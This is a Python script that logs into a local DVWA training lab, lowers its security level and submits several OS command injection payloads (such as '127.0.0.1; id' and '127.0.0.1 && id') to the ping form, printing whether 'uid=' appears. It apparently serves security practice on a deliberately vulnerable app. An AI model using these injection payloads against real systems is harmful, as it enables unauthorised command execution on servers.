"""Verify OS command injection executes in the isolated DVWA lab and print the response."""
import argparse
import re

import requests

TOKEN = re.compile(r"user_token'\s+value='([0-9a-f]+)'")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:4280")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="password")
    a = ap.parse_args()
    s = requests.Session()
    r = s.get(f"{a.base}/login.php", timeout=10)
    d = {"username": a.user, "password": a.password, "Login": "Login"}
    m = TOKEN.search(r.text)
    if m:
        d["user_token"] = m.group(1)
    s.post(f"{a.base}/login.php", data=d, timeout=10)
    r = s.get(f"{a.base}/security.php", timeout=10)
    m = TOKEN.search(r.text)
    sd = {"security": "low", "seclev_submit": "Submit"}
    if m:
        sd["user_token"] = m.group(1)
    s.post(f"{a.base}/security.php", data=sd, timeout=10)
    s.cookies.set("security", "low")
    r = s.get(f"{a.base}/security.php", timeout=10)
    lvl = re.search(r"Security Level is currently[^<]*", r.text)
    print("Security level:", lvl.group(0) if lvl else "(khong doc duoc)")

    def token():
        rr = s.get(f"{a.base}/vulnerabilities/exec/", timeout=10)
        mm = TOKEN.search(rr.text)
        return mm.group(1) if mm else None

    for pl in ["127.0.0.1", "127.0.0.1; id", "127.0.0.1 | id", "127.0.0.1 && id",
               "127.0.0.1%0aid", "; id", "127.0.0.1;id"]:
        data = {"ip": pl, "Submit": "Submit"}
        tk = token()
        if tk:
            data["user_token"] = tk
        rr = s.post(f"{a.base}/vulnerabilities/exec/", data=data, timeout=15)
        pre = re.findall(r"<pre>(.*?)</pre>", rr.text, re.S)
        pre_txt = " | ".join(re.sub(r"\s+", " ", p).strip() for p in pre)[:400]
        print(f"\npayload {pl!r}")
        print("  uid= :", "uid=" in rr.text, "| <pre>:", pre_txt if pre else "(khong co)")

if __name__ == "__main__":
    main()
